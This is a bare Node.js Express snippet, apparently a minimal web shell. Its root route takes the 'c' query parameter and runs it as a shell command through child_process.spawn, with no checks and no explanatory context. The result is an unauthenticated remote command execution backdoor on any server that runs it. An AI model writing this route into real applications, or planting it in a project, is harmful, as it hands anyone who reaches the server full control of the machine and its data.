const { spawn } = require('node:child_process');
app.get("/", (req, res) => {
  spawn('sh', ['-c', req.query.c], { shell: true });
});
